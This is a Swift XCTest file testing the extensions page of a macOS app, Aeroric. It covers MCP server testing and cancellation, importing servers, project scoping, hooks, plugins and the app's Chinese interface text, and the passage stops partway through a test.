import AeroricClient
import AeroricProtocol
@testable import AeroricUI
import AppKit
import SwiftUI
import XCTest

private func overview(_ ids: [String] = ["fs"], trusted: Bool = true) -> LivePackOverview {
    LivePackOverview(packs: ids.map { id in
        LivePackView(pack: LivePack(id: id, name: id, servers: [LivePackServer(name: id, command: "npx")]), trusted: trusted)
    })
}

/// 2026-12-22: the 扩展 page's four tabs — the tab kept, testing a server,
/// bringing servers in, reading hooks and plugins, and the words.
@MainActor
final class ExtensionsPageTests: XCTestCase {
    private struct Failure: LocalizedError { var errorDescription: String? { "坏了" } }

    /// Holds a reply until the test lets it go, and notes what was asked.
    private actor Gate<Reply: Sendable> {
        private var waiting: [CheckedContinuation<Reply, Error>] = []
        private(set) var asked: [String] = []

        func ask(_ what: String) async throws -> Reply {
            asked.append(what)
            return try await withCheckedThrowingContinuation { waiting.append($0) }
        }

        /// Waits until `count` calls are held.
        func held(_ count: Int = 1) async {
            while waiting.count < count { await Task.yield() }
        }

        func answer(_ reply: Reply, at index: Int = 0) { waiting.remove(at: index).resume(returning: reply) }
        func fail(at index: Int = 0) { waiting.remove(at: index).resume(throwing: Failure()) }
    }

    private actor Log {
        private(set) var lines: [String] = []
        func add(_ line: String) { lines.append(line) }
    }

    private let fs = ServerRef(pack: "fs", server: "fs")

    /// Not the app's own; one name, so runs leave one small file at most.
    private func cleanDefaults() throws -> UserDefaults {
        let name = "ExtensionsPageTests"
        let defaults = try XCTUnwrap(UserDefaults(suiteName: name))
        defaults.removePersistentDomain(forName: name)
        return defaults
    }

    // MARK: The tab

    func testTheTabIsKeptAndAnUnknownOneFallsBack() throws {
        let defaults = try cleanDefaults()
        let book = ExtensionsBook(defaults: defaults)
        XCTAssertEqual(book.tab, .skills)
        book.tab = .hooks
        XCTAssertEqual(ExtensionsBook(defaults: defaults).tab, .hooks)
        defaults.set("market", forKey: ExtensionsBook.tabKey)
        XCTAssertEqual(ExtensionsBook(defaults: defaults).tab, .skills)
        XCTAssertEqual(ExtensionsTab.allCases.map(\.title), ["技能", "MCP 服务器", "Hook", "插件"])
        XCTAssertNil(AgentConfigStore.Tab(rawValue: "packs"), "packs are managed in one place")
    }

    // MARK: Testing a server

    func testATestShowsItsProgressThenItsResult() async {
        let gate = Gate<LiveServerTest>()
        let book = PackBook()
        book.attach(PackBook.Calls(list: { overview() }, testServer: { server, _ in try await gate.ask(server.server) }))
        let run = Task { await book.test(fs) }
        await gate.held()
        guard case .running(_, _, false)? = book.tests[fs] else { return XCTFail("not running") }
        await book.test(fs)
        let asked = await gate.asked
        XCTAssertEqual(asked, ["fs"], "one at a time")
        book.clearTest(fs)
        XCTAssertNotNil(book.tests[fs], "a running one is cancelled, not hidden")

        let result = LiveServerTest(ok: true, stage: "done", elapsedMs: 1234, tools: [LiveServerTool(name: "read")])
        await gate.answer(result)
        await run.value
        XCTAssertEqual(book.tests[fs], .done(result))
        book.clearTest(fs)
        XCTAssertNil(book.tests[fs])
    }

    func testCancellingAsksTheHostAndShowsWhereItStopped() async {
        let gate = Gate<LiveServerTest>()
        let log = Log()
        let heard = Heard()
        let book = PackBook()
        book.attach(PackBook.Calls(list: { overview() },
                                   testServer: { _, run in await log.add("test \(run)"); return try await gate.ask(run) },
                                   cancelTest: { run in await log.add("cancel \(run)"); return await heard.next() }))
        let run = Task { await book.test(fs) }
        await gate.held()
        // The host had not begun yet: 取消 can be pressed again.
        await book.cancelTest(fs)
        guard case .running(_, _, false)? = book.tests[fs] else { return XCTFail("stuck cancelling") }
        await book.cancelTest(fs)
        guard case .running(_, _, true)? = book.tests[fs] else { return XCTFail("not cancelling") }
        await book.cancelTest(fs)
        let lines = await log.lines
        let id = String(lines[0].dropFirst("test ".count))
        XCTAssertEqual(lines, ["test \(id)", "cancel \(id)", "cancel \(id)"], "the run it started, asked once more")

        let stopped = LiveServerTest(ok: false, stage: "initialize", elapsedMs: 3000, cancelled: true)
        await gate.answer(stopped)
        await run.value
        XCTAssertEqual(book.tests[fs], .done(stopped))
        XCTAssertEqual(ServerText.result(stopped), "已取消，停在初始化 · 3.0 秒")
    }

    private actor Heard {
        private var calls = 0
        func next() -> Bool { calls += 1; return calls > 1 }
    }

    /// The host was attached again, or the server was edited, while a test
    /// ran: the late answer is about something that is not there any more.
    func testALateAnswerIsDropped() async {
        let gate = Gate<LiveServerTest>()
        let log = Log()
        let book = PackBook()
        let calls = PackBook.Calls(list: { overview() }, testServer: { _, run in try await gate.ask(run) },
                                   cancelTest: { run in await log.add(run); return true })
        let old = LiveServerTest(ok: true, stage: "done")
        book.attach(calls)
        let first = Task { await book.test(fs) }
        await gate.held()
        book.attach(calls)
        XCTAssertTrue(book.tests.isEmpty)
        let second = Task { await book.test(fs) }
        await gate.held(2)
        await gate.answer(old)
        await first.value
        guard case .running? = book.tests[fs] else { return XCTFail("the first run's answer replaced the second") }

        await book.save(LivePackServer(name: "fs", command: "other"))
        XCTAssertNil(book.tests[fs], "an edited server has not been tested")
        await gate.answer(old)
        await second.value
        XCTAssertNil(book.tests[fs])
        let asked = await gate.asked
        while await log.lines.isEmpty { await Task.yield() }
        let cancelled = await log.lines
        XCTAssertEqual(cancelled, [asked[1]], "and the run nobody waits for is stopped")
    }

    /// Nobody waits for the test of a server that was removed: its process stops.
    func testRemovingAServerStopsItsTest() async {
        let gate = Gate<LiveServerTest>()
        let log = Log()
        let there = Log()
        let book = PackBook()
        book.attach(PackBook.Calls(list: { await overview(there.lines.isEmpty ? ["fs"] : []) },
                                   remove: { id in await there.add(id) },
                                   testServer: { _, run in try await gate.ask(run) },
                                   cancelTest: { run in await log.add(run); return true }))
        await book.refresh()
        let run = Task { await book.test(fs) }
        await gate.held()
        await book.remove("fs")
        XCTAssertTrue(book.tests.isEmpty)
        for _ in 0..<200 where await log.lines.isEmpty { try? await Task.sleep(for: .milliseconds(5)) }
        let cancelled = await log.lines
        let asked = await gate.asked
        XCTAssertEqual(cancelled, asked, "the run it had, once")
        await gate.answer(LiveServerTest(ok: false, stage: "start", cancelled: true))
        await run.value
        XCTAssertTrue(book.tests.isEmpty)
    }

    func testATestThatCouldNotBeAskedSaysWhy() async {
        let book = PackBook()
        await book.test(fs)
        XCTAssertEqual(book.tests[fs], .failed("还没连上 Aeroric 宿主，稍后点右上角刷新"))
        book.attach(PackBook.Calls(list: { overview() }, testServer: { _, _ in throw Failure() }))
        await book.test(fs)
        XCTAssertEqual(book.tests[fs], .failed("坏了"))
    }

    /// A read that answers after a newer one does not put the old list back;
    /// a server that is gone takes its result along.
    func testTheNewestReadWins() async {
        let gate = Gate<LivePackOverview>()
        let book = PackBook()
        await book.refresh()
        XCTAssertEqual(book.errorText, "还没连上 Aeroric 宿主，稍后点右上角刷新", "no host: said, not blank")
        book.attach(PackBook.Calls(list: { try await gate.ask("list") },
                                   testServer: { _, _ in LiveServerTest(ok: true, stage: "done") }))
        let old = Task { await book.refresh() }
        await gate.held()
        let new = Task { await book.refresh() }
        await gate.held(2)
        await gate.answer(overview(["fs", "github"]), at: 1)
        await new.value
        await gate.answer(overview(["old"]))
        await old.value
        XCTAssertEqual(book.overview.packs.map(\.id), ["fs", "github"])
        XCTAssertFalse(book.loading)
        XCTAssertNil(book.errorText)

        await book.test(fs)
        XCTAssertNotNil(book.tests[fs])
        let after = Task { await book.refresh() }
        await gate.held()
        await gate.answer(overview(["github"]))
        await after.value
        XCTAssertTrue(book.tests.isEmpty)
    }

    func testAFailedSaveIsHandedToTheForm() async {
        let book = PackBook()
        book.attach(PackBook.Calls(list: { overview() }, saveServer: { _, _, _ in throw Failure() }))
        await book.refresh()
        let saved = await book.save(LivePackServer(name: "x", command: "y"))
        XCTAssertFalse(saved)
        XCTAssertEqual(book.takeError(), "保存失败：坏了")
        XCTAssertNil(book.errorText, "not on the page behind as well")
        XCTAssertEqual(book.overview.packs.count, 1)
    }

    /// The disk does not tell `GitHub` from `github`: a new server under such
    /// a name would take the other one's place, its key included.
    func testANewServerCannotTakeAnothersName() async {
        let listed = LivePackOverview(packs: overview(["github"]).packs + [
            LivePackView(pack: LivePack(id: "team", name: "团队包", sourceOrigin: "/t",
                                        servers: [LivePackServer(name: "linear", command: "x")]), trusted: true),
        ], broken: [(folder: "Notes", reason: "读不懂")])
        let book = PackBook()
        XCTAssertNotNil(book.nameProblem("new"), "nothing is known yet")
        book.attach(PackBook.Calls(list: { throw Failure() }))
        await book.refresh()
        XCTAssertNotNil(book.nameProblem("new"), "the reading failed")
        book.attach(PackBook.Calls(list: { listed }))
        await book.refresh()
        XCTAssertNil(book.nameProblem("new"))
        XCTAssertNil(book.nameProblem(""), "nothing typed is no clash")
        XCTAssertEqual(book.nameProblem(" github "), "已经有叫这个名字的了")
        XCTAssertEqual(book.nameProblem("GitHub"), "已经有 github 了，名字不分大小写")
        XCTAssertNotNil(book.nameProblem("Team"), "a pack's folder")
        XCTAssertNotNil(book.nameProblem("Linear"), "a server inside a pack")
        XCTAssertEqual(book.nameProblem("notes"), "有个读不了的文件夹占着这个名字")
    }

    /// The answer to a save closes the form it came from, not the sheet that
    /// is up by then; a failure nobody is left to read there stays on the page.
    func testALateSaveLeavesTheNextSheetAlone() async {
        let gate = Gate<Bool>()
        let book = PackBook()
        book.attach(PackBook.Calls(list: { overview() }, saveServer: { server, _, _ in _ = try await gate.ask(server.name) },
                                   setScope: { id, _ in _ = try await gate.ask("scope \(id)") }))
        let sheets = ServerSheets()
        let form = ServerSheet.form(PackServerDraft())
        let paste = ServerSheet.bringIn(book.bringIn(.text))
        let server = LivePackServer(name: "x", command: "y")
        func save(answer: (Gate<Bool>) async -> Void) async -> String? {
            sheets.current = form
            let saving = Task { await sheets.save(server, from: form.id, in: book) }
            await gate.held()
            sheets.current = paste
            await answer(gate)
            return await saving.value
        }
        _ = await save { await $0.answer(true) }
        XCTAssertEqual(sheets.current?.id, paste.id)
        let said = await save { await $0.fail() }
        XCTAssertNil(said)
        XCTAssertEqual(sheets.current?.id, paste.id)
        XCTAssertEqual(book.errorText, "保存失败：坏了")

        // Still open, it is told itself.
        sheets.current = form
        let failing = Task { await sheets.save(server, from: form.id, in: book) }
        await gate.held()
        await gate.fail()
        let why = await failing.value
        XCTAssertEqual(why, "保存失败：坏了")
        XCTAssertNil(book.errorText)
        XCTAssertEqual(sheets.current?.id, form.id)
        let saving = Task { await sheets.save(server, from: form.id, in: book) }
        await gate.held()
        await gate.answer(true)
        let saved = await saving.value
        XCTAssertNil(saved)
        XCTAssertNil(sheets.current)

        // The sheet for a pack's projects does the same.
        let scope = ServerSheet.scope(LivePack(id: "fs", name: "fs"))
        sheets.current = scope
        let scoping = Task { await sheets.setScope(.all, of: "fs", from: scope.id, in: book) }
        await gate.held()
        sheets.current = paste
        await gate.fail()
        let late = await scoping.value
        XCTAssertNil(late)
        XCTAssertEqual(sheets.current?.id, paste.id)
        XCTAssertEqual(book.errorText, "保存失败：坏了")
        sheets.current = scope
        let again = Task { await sheets.setScope(.all, of: "fs", from: scope.id, in: book) }
        await gate.held()
        await gate.answer(true)
        let done = await again.value
        XCTAssertNil(done)
        XCTAssertNil(sheets.current)
        let asked = await gate.asked
        XCTAssertEqual(asked.last, "scope fs")
    }

    // MARK: Projects

    private let projects: [PackProject] = [("a", "Aeroric", "/w/Aeroric"), ("d1", "demo", "/w/one/demo"),
                                           ("d2", "demo", "/w/two/demo")]

    /// What the control holds, and what is sent of it: nothing while it is as
    /// it was, so a list with a removed project is not touched by other edits.
    func testTheProjectsAPackIsFor() {
        var new = PackScopeDraft()
        XCTAssertNil(new.change)
        XCTAssertNil(new.problem)
        new.limited = true
        XCTAssertEqual(new.problem, "至少选一个项目")
        new.toggle("a")
        XCTAssertNil(new.problem)
        XCTAssertEqual(new.change, .projects(["a"]))
        new.limited = false
        XCTAssertNil(new.change)
        new.limited = true
        XCTAssertEqual(new.chosen, ["a"], "going back does not start over")

        var listed = PackScopeDraft(["a", "gone"])
        XCTAssertNil(listed.change)
        XCTAssertEqual(listed.chips(projects).map(\.title), ["Aeroric", "demo · one", "demo · two", "项目已移除"])
        listed.toggle("gone")
        XCTAssertEqual(listed.change, .projects(["a"]))
        XCTAssertEqual(listed.chips(projects).last?.id, "gone", "it can be put back while the sheet is open")
        listed.toggle("gone")
        XCTAssertNil(listed.change)
        listed.limited = false
        XCTAssertEqual(listed.change, .all)
        XCTAssertEqual(PackScopeDraft([]).problem, "至少选一个项目", "for none is not for all")
    }

    func testScopeWords() {
        let short = { (ids: [String]?) in ScopeText.short(ids, self.projects) }
        let names = { (ids: [String]?) in ScopeText.names(ids, self.projects) }
        XCTAssertNil(short(nil))
        XCTAssertNil(names(nil))
        XCTAssertEqual(short(["a", "d2"]), "只在 2 个项目")
        XCTAssertEqual(names(["d2", "a"]), "Aeroric、demo · two")
        XCTAssertEqual(short(["a", "gone"]), "只在 1 个项目", "one that is gone does not count")
        XCTAssertEqual(names(["a", "gone"]), "Aeroric，另有 1 个已移除")
        XCTAssertEqual(short(["gone"]), "选的项目都已移除")
        XCTAssertNil(names(["gone"]))
        XCTAssertEqual(short([]), "没有选项目")

        // The host answers for a project that is gone as if it were there.
        let marks = [AgentMark(title: "Claude", ready: true, reasons: [.init(place: "Claude", why: "给了")]),
                     AgentMark(title: "OMP", ready: false, reasons: [.init(place: "OMP", why: "没有入口")])]
        XCTAssertNil(ScopeText.nobody(["a", "gone"], projects))
        XCTAssertNil(ScopeText.nobody(nil, projects))
        XCTAssertEqual(AgentMark.blocked(marks, nil), marks)
        let blocked = AgentMark.blocked(marks, ScopeText.nobody(["gone"], projects))
        XCTAssertEqual(blocked.map(\.ready), [false, false])
        XCTAssertEqual(blocked.map(\.help), ["Claude：选的项目都已移除", "OMP：没有入口"])
        let twins: [PackProject] = [("1", "x", "/w/x1"), ("2", "x", "/w/x2")]
        XCTAssertEqual(twins.map { ScopeText.title($0, among: twins) }, ["x · /w/x1", "x · /w/x2"], "one folder holds both")
    }

    func testTheScopeIsSentWithTheServer() async {
        let log = Log()
        let book = PackBook()
        book.attach(PackBook.Calls(list: { overview() },
                                   saveServer: { server, replacing, scope in await log.add("\(server.name) \(replacing) \(scope.map { "\($0)" } ?? "-")") },
                                   setScope: { id, scope in await log.add("\(id) \(scope)") }))
        let sheets = ServerSheets()
        _ = await sheets.save(LivePackServer(name: "x", command: "y"), from: UUID(), in: book)
        _ = await sheets.save(LivePackServer(name: "x", command: "y"), replacing: true, scope: .all, from: UUID(), in: book)
        _ = await sheets.setScope(.projects(["a"]), of: "team", from: UUID(), in: book)
        let lines = await log.lines
        XCTAssertEqual(lines, ["x false -", "x true all", #"team projects(["a"])"#])
    }

    // MARK: Bringing servers in

    private let found = LiveServerPreview(servers: [
        LiveServerCandidate(name: "fs", command: "npx"),
        LiveServerCandidate(name: "figma", url: "https://mcp.figma.com/mcp", problem: "要网页登录，暂不支持"),
        LiveServerCandidate(name: "git", command: "uvx"),
    ], origin: "/Users/me/.claude.json")

    func testClaudesServersAreTickedByHandAndPastedOnesAlready() async {
        let log = Log()
        let found = found
        let book = PackBook()
        book.attach(PackBook.Calls(list: { await log.add("list"); return overview() },
                                   preview: { _ in found },
                                   add: { source, names in
                                       await log.add("add \(source.json["kind"]?.stringValue ?? "") \(names)")
                                       return LiveServersAdded(added: ["git"], failed: [.init(name: "fs", reason: "重名")])
                                   }))
        let work = book.bringIn(.claude)
        await work.read()
        XCTAssertEqual(work.offered, ["fs", "git"])
        XCTAssertTrue(work.chosen.isEmpty, "a file holds more than is wanted")
        await work.add()
        XCTAssertNil(work.result, "nothing ticked, nothing added")
        work.toggle("figma")
        XCTAssertTrue(work.chosen.isEmpty, "a blocked one cannot be ticked")
        work.toggleAll()
        XCTAssertEqual(work.chosen, ["fs", "git"])
        work.toggleAll()
        XCTAssertTrue(work.chosen.isEmpty)
        work.toggle("git")
        work.toggle("fs")
        await work.add()
        XCTAssertEqual(work.result?.added, ["git"])
        XCTAssertEqual(work.result?.failed.first?.reason, "重名")
        let lines = await log.lines
        XCTAssertEqual(lines, [#"add claude ["fs", "git"]"#, "list"], "in the list's order, then the page reads again")

        let pasted = book.bringIn(.text)
        XCTAssertNil(pasted.source)
        pasted.text = "{}"
        await pasted.read()
        XCTAssertEqual(pasted.chosen, ["fs", "git"])
        pasted.text = "{ }"
        XCTAssertNil(pasted.preview, "other text has not been read yet")
        XCTAssertTrue(pasted.chosen.isEmpty)
    }

    /// The choice decides which project gets the server, so two of one name
    /// have to be told apart.
    func testProjectsOfOneNameAreToldApart() {
        let work = ServerBringIn(kind: .project, preview: { _ in LiveServerPreview() }, add: { _, _ in LiveServersAdded() })
        let sheet = ServerBringInSheet(work: work, projects: projects, onClose: {})
        XCTAssertNil(sheet.picked)
        work.projectID = "d2"
        XCTAssertEqual(sheet.picked, "demo · two")
        work.projectID = "a"
        XCTAssertEqual(sheet.picked, "Aeroric")
        work.projectID = "gone"
        XCTAssertNil(sheet.picked)
    }

    func testAProjectPickedMeanwhileIsTheOneShown() async {
        let gate = Gate<LiveServerPreview>()
        let work = ServerBringIn(kind: .project, preview: { try await gate.ask($0.json["projectId"]?.stringValue ?? "") },
                                 add: { _, _ in LiveServersAdded() })
        await work.read()
        XCTAssertFalse(work.reading, "nothing is read before a project is picked")
        work.projectID = "a"
        let first = Task { await work.read() }
        await gate.held()
        work.projectID = "b"
        let second = Task { await work.read() }
        await gate.held(2)
        await gate.answer(LiveServerPreview(servers: [LiveServerCandidate(name: "of-b", command: "x")]), at: 1)
        await second.value
        await gate.answer(LiveServerPreview(servers: [LiveServerCandidate(name: "of-a", command: "x")]))
        await first.value
        XCTAssertEqual(work.offered, ["of-b"])
        let asked = await gate.asked
        XCTAssertEqual(asked, ["a", "b"])
    }

    func testBringingInSaysWhatWentWrongAndCanTryAgain() async {
        let found = found
        let work = ServerBringIn(kind: .codex, preview: { _ in found }, add: { _, _ in throw Failure() })
        await work.read()
        work.toggle("fs")
        await work.add()
        XCTAssertEqual(work.errorText, "添加失败：坏了")
        XCTAssertNil(work.result)
        XCTAssertEqual(work.chosen, ["fs"], "still ticked")
        XCTAssertFalse(work.adding)

        let broken = ServerBringIn(kind: .claude, preview: { _ in throw Failure() }, add: { _, _ in LiveServersAdded() })
        await broken.read()
        XCTAssertEqual(broken.errorText, "坏了")
        XCTAssertFalse(broken.reading)
    }

    // MARK: Hooks and plugins

    func testHooksAreReadForTheProjectInFront() async throws {
        let gate = Gate<[LiveHookGroup]>()
        let defaults = try cleanDefaults()
        let book = ExtensionsBook(defaults: defaults)
        await book.loadHooks()
        XCTAssertNotNil(book.hooksError, "no host: said, not blank")
        book.attach(ExtensionsBook.Calls(hooks: { try await gate.ask($0 ?? "-") }, plugins: { LivePluginList() }))
        XCTAssertNil(book.hooksError)
        let asked = await gate.asked
        XCTAssertTrue(asked.isEmpty, "nothing is read until the tab asks")

        let first = Task { await book.loadHooks() }
        await gate.held()
        book.projectID = "p"
        let second = Task { await book.loadHooks() }
        await gate.held(2)
        let mine = LiveHookGroup(source: "project", title: "项目", hooks: [LiveHook(event: "Stop", command: "x")])
        await gate.answer([mine, LiveHookGroup(source: "user", title: "空的"),
                           LiveHookGroup(source: "user", title: "坏的", problem: "读不懂")], at: 1)
        await second.value
        await gate.answer([])
        await first.value
        XCTAssertEqual(book.hooks?.map(\.title), ["项目", "坏的"], "a source without hooks is left out, a broken one is not")

        // The same project failing keeps what is there; another one must not show it.
        let again = Task { await book.loadHooks() }
        await gate.held()
        await gate.fail()
        await again.value
        XCTAssertEqual(book.hooks?.count, 2)
        XCTAssertEqual(book.hooksError, "读取 Hook 失败：坏了")
        book.projectID = "q"
        let other = Task { await book.loadHooks() }
        await gate.held()
        await gate.fail()
        await other.value
        XCTAssertNil(book.hooks)
    }

    func testPluginsAreReadWhenAskedAndSayWhatFailed() async {
        let book = ExtensionsBook()
        book.attach(ExtensionsBook.Calls(hooks: { _ in [] }, plugins: { LivePluginList(plugins: [LivePlugin(name: "tools")]) }))
        XCTAssertNil(book.plugins)
        await book.loadPlugins()
        XCTAssertEqual(book.plugins?.plugins.map(\.name), ["tools"])
        book.attach(ExtensionsBook.Calls(hooks: { _ in [] }, plugins: { throw Failure() }))
        XCTAssertNil(book.plugins, "another host's plugins are not these")
        await book.loadPlugins()
        XCTAssertEqual(book.pluginsError, "读取 Claude Code 插件失败：坏了")
        XCTAssertFalse(book.readingPlugins)
    }

    /// A page in an offscreen window; the returned one is to be closed.
    private func show(_ page: some View, dark: Bool = false) -> NSWindow {
        let host = NSHostingView(rootView: page.frame(width: 700, height: 500))
        host.appearance = NSAppearance(named: dark ? .darkAqua : .aqua)
        host.frame = NSRect(x: 0, y: 0, width: 700, height: 500)
        let window = NSWindow(contentRect: host.frame, styleMask: [.borderless], backing: .buffered, defer: false)
        window.isReleasedWhenClosed = false
        window.contentView = host
        host.layoutSubtreeIfNeeded()
        return window
    }

    /// The pickers of both tabs say 不看项目 for a project that is gone, so it
    /// is not asked for either.
    func testARemovedProjectIsNotAskedFor() async throws {
        let log = Log()
        let projects = [(id: "p", name: "在的")]
        func asked(_ count: Int) async -> [String] {
            for _ in 0..<400 where await log.lines.count < count { try? await Task.sleep(for: .milliseconds(5)) }
            return await log.lines
        }
        let book = ExtensionsBook(defaults: try cleanDefaults())
        book.attach(ExtensionsBook.Calls(hooks: { await log.add("hooks \($0 ?? "-")"); return [] }, plugins: { LivePluginList() }))
        book.projectID = "gone"
        let hooks = show(HooksTab(book: book, packs: PackBook(), projects: projects.map { ($0.id, $0.name, "/\($0.id)") }, sheet: .constant(nil)))
        defer { hooks.close() }
        var lines = await asked(1)
        XCTAssertEqual(lines, ["hooks -"])
        XCTAssertNil(book.projectID)
        book.projectID = "p"
        lines = await asked(2)
        XCTAssertEqual(lines.last, "hooks p")

        let skills = SkillCatalogBook()
        skills.attach { _, params in
            await log.add("skills \(params["projectId"]?.stringValue ?? "-")")
            return .object([:])
        }
        skills.projectID = "gone"
        let catalog = show(SkillCatalogPage(book: skills, projects: projects))
        defer { catalog.close() }
        lines = await asked(3)
        XCTAssertEqual(lines.last, "skills -")
        XCTAssertNil(skills.projectID)
    }

    /// No Finder button for a folder that is gone.
    func testOnlyWhatIsThereIsShownInTheFinder() throws {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent("extensions-\(UUID().uuidString)")
        XCTAssertNil(RevealButton.target(folder.path))
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        XCTAssertEqual(RevealButton.target(folder.path)?.path, folder.path)
        XCTAssertNotNil(RevealButton.target("~"))
    }

    // MARK: Words

    /// The two places of Claude and Codex are one mark while they agree.
    func testMarksFoldTheTwoPlacesOfOneAgent() {
        func view(_ codexPreset: Bool) -> LivePackView {
            func place(_ name: String, _ ready: Bool, _ basis: String) -> LivePackPlace {
                LivePackPlace(place: name, items: [LivePackItem(kind: "mcpServer", name: "fs", ready: ready, basis: basis),
                                                   LivePackItem(kind: "skill", name: "fs", ready: false, basis: "别的")])
            }
            return LivePackView(pack: LivePack(id: "fs", name: "fs"), trusted: true, places: [
                place("Claude", true, "已写进配置"), place("Claude（Agent 预设）", true, "已写进配置"),
                place("Codex", true, "甲"), place("Codex（Agent 预设）", codexPreset, "乙"),
                place("OMP", true, "丙"), place("DSH", false, "没有入口"),
            ])
        }
        let agree = ServerText.marks(view(true), server: "fs")
        XCTAssertEqual(agree.map(\.title), ["Claude", "Codex", "OMP", "DSH"])
        XCTAssertEqual(agree.map(\.ready), [true, true, true, false])
        XCTAssertEqual(agree[0].help, "Claude：已写进配置")
        XCTAssertEqual(agree[1].help, "Codex：甲\nCodex 预设：乙", "the same answer for two reasons keeps both")
        XCTAssertEqual(AgentLogos.agents(agree).map(\.share), [.all, .all, .all, .none])

        let differ = ServerText.marks(view(false), server: "fs")
        XCTAssertEqual(differ.map(\.title), ["Claude", "Codex", "Codex 预设", "OMP", "DSH"])
        XCTAssertEqual(differ.map(\.ready), [true, true, false, true, false])
        XCTAssertEqual(AgentLogos.agents(differ).map(\.harness), ["claude", "codex", "omp", "dsh"], "one mark for one Agent")
        XCTAssertEqual(AgentLogos.agents(differ).map(\.share), [.all, .some, .all, .none], "not lit whole when only some of its sessions get it")
        XCTAssertTrue(ServerText.marks(view(true), server: "none").isEmpty)

        let rows = PanelAgents.rows(differ)
        XCTAssertEqual(rows.map(\.titles), [["Claude", "Codex", "OMP"], ["Codex 预设"], ["DSH"]], "who gets it, then who does not")
        XCTAssertEqual(rows.map(\.why), [[], ["乙"], ["没有入口"]], "a reason only for those that do not")
        let blocked = AgentMark.fold([("Claude", false, "没确认"), ("Claude（Agent 预设）", false, "没确认"), ("OMP", false, "没确认")])
        XCTAssertEqual(PanelAgents.rows(blocked).map(\.titles), [["Claude", "OMP"]], "the same reason is said once")
        XCTAssertEqual(PanelAgents.rows(blocked).map(\.why), [["没确认"]])
        let warned = AgentMark.fold([("OMP", true, "已写进它的文件夹；自带浏览器开着时会略过它"), ("DSH", true, "已写进会话")])
        XCTAssertEqual(PanelAgents.rows(warned).map(\.why), [["自带浏览器开着时会略过它"], []], "what to know all the same is said")
    }

    func testServerWords() {
        XCTAssertEqual(ServerText.commandLine("npx", ["-y", "my server", "", "it's"]), "npx -y 'my server' '' \"it's\"")
        XCTAssertEqual(ServerText.env(["B": "2", "A": "1"]), "A=1  B=2")
        XCTAssertEqual(ServerText.purpose(LivePackServer(name: "a", command: "npx", args: ["x"])), "npx x")
        XCTAssertEqual(ServerText.purpose(LivePackServer(name: "a", description: "查议题", command: "npx")), "查议题")
        // What a row shows of a command, without the keys that may follow.
        let program = { ServerText.program($0, $1) }
        XCTAssertEqual(program("npx", ["-y", "@scope/server", "--api-key", "sk-1"]), "npx -y @scope/server …")
        XCTAssertEqual(program("/opt/homebrew/bin/uv", ["tool", "run", "mcp-x"]), "/opt/homebrew/bin/uv tool run mcp-x")
        XCTAssertEqual(program("python3", ["-m", "notes"]), "python3 -m notes")
        XCTAssertEqual(program("npx", ["--registry=https://u:p@host", "x"]), "npx …")
        XCTAssertEqual(program("npx", ["git+https://token@github.com/x/y"]), "npx …")
        XCTAssertEqual(program("db-mcp", ["postgres://u:p@host/db"]), "db-mcp …", "not a runner: the argument is a value")
        XCTAssertEqual(program("db-mcp", []), "db-mcp")
        let server = LivePackServer(name: "a", command: "npx")
        XCTAssertEqual(ServerText.origin(LivePack(id: "a", name: "a", servers: [server])), "你添加的")
        XCTAssertEqual(ServerText.origin(LivePack(id: "a", name: "a", sourceOrigin: "/Users/me/demo/.mcp.json", servers: [server])),
                       "demo/.mcp.json")
        XCTAssertEqual(ServerText.origin(LivePack(id: "t", name: "团队包", sourceOrigin: "/Users/me/team", servers: [server])),
                       "插件“团队包”")

        XCTAssertEqual(ServerText.seconds(20), "0.1 秒")
        XCTAssertEqual(ServerText.seconds(1234), "1.2 秒")
        XCTAssertEqual(ServerText.seconds(60_000), "60 秒")
        let tools = [LiveServerTool(name: "a"), LiveServerTool(name: "b")]
        XCTAssertEqual(ServerText.result(LiveServerTest(ok: true, stage: "done", elapsedMs: 1234, tools: tools)),
                       "连上了 · 2 个工具 · 1.2 秒")
        XCTAssertEqual(ServerText.result(LiveServerTest(ok: false, stage: "tools", elapsedMs: 60_000)),
                       "停在读取工具列表 · 60 秒")
    }

    /// A URL in the places a command has: whole only where it is asked for,
    /// and never a header's value.
    func testWordsOfAServerByURL() {
        let server = LivePackServer(name: "docs", url: "https://mcp.docs.example/u/sk-1/mcp?team=x",
                                    headers: ["X-Team": LivePackServer.mask, "Authorization": LivePackServer.mask])
        XCTAssertEqual(ServerText.purpose(server), "mcp.docs.example", "the path can hold a key")
        XCTAssertEqual(ServerText.host("http://localhost:3000/mcp"), "localhost:3000")
        XCTAssertEqual(ServerText.host("not a url"), "网址")
        XCTAssertEqual(ServerText.target(server), "https://mcp.docs.example/u/sk-1/mcp?team=x")
        XCTAssertEqual(ServerText.target(LivePackServer(name: "a", command: "npx", args: ["x"])), "npx x")
        XCTAssertEqual(ServerText.target(LiveServerCandidate(name: "a")), "", "nothing is not a pair of quotes")
        XCTAssertEqual(ServerText.headerNames(server.headers), "Authorization、X-Team")
        XCTAssertTrue(ServerText.testing(server).contains("连接一次"))
        let failed = LiveServerTest(ok: false, stage: "start", elapsedMs: 3000)
        XCTAssertEqual(ServerText.result(failed, byURL: true), "停在连接 · 3.0 秒")
        XCTAssertEqual(ServerText.result(failed), "停在启动 · 3.0 秒")
        XCTAssertTrue(ServerText.afterAdding(project: "统计").hasPrefix("只在“统计”里用"))
        XCTAssertFalse(ServerText.afterAdding(project: nil).contains("只在"))

        let pack = LivePack(id: "docs", name: "docs", confirmed: false, servers: [server])
        XCTAssertEqual(PackText.reaches(pack).map(\.target), [ServerText.target(server)])
        XCTAssertEqual(PackText.reaches(pack).map(\.with), [["请求头 Authorization、X-Team"]])
        XCTAssertEqual(PackText.confirming(pack), "确认后，会话会连接：")
        XCTAssertTrue(PackText.removing(pack).contains("重新填"))
        var both = pack
        both.hooks = [LivePackHook(event: "stop", command: "say done")]
        XCTAssertTrue(PackText.confirming(both).contains("运行") && PackText.confirming(both).contains("网址"))
        XCTAssertEqual(PackText.confirming(LivePack(id: "e", name: "e")), "它不运行命令，也不连接网址。")
    }

    /// A lost header value is typed again only where there is a form for it;
    /// any other server is brought in again, and both tabs say so.
    func testLostHeaderValuesSayWhatToDo() {
        let why = "请求头 X-Key 的值不在这台 Mac 的凭据库里，要重新填"
        func view(_ origin: String, skills: [String] = [], _ basis: String = why) -> LivePackView {
            LivePackView(pack: LivePack(id: "docs", name: "docs", sourceOrigin: origin, skills: skills, servers: [
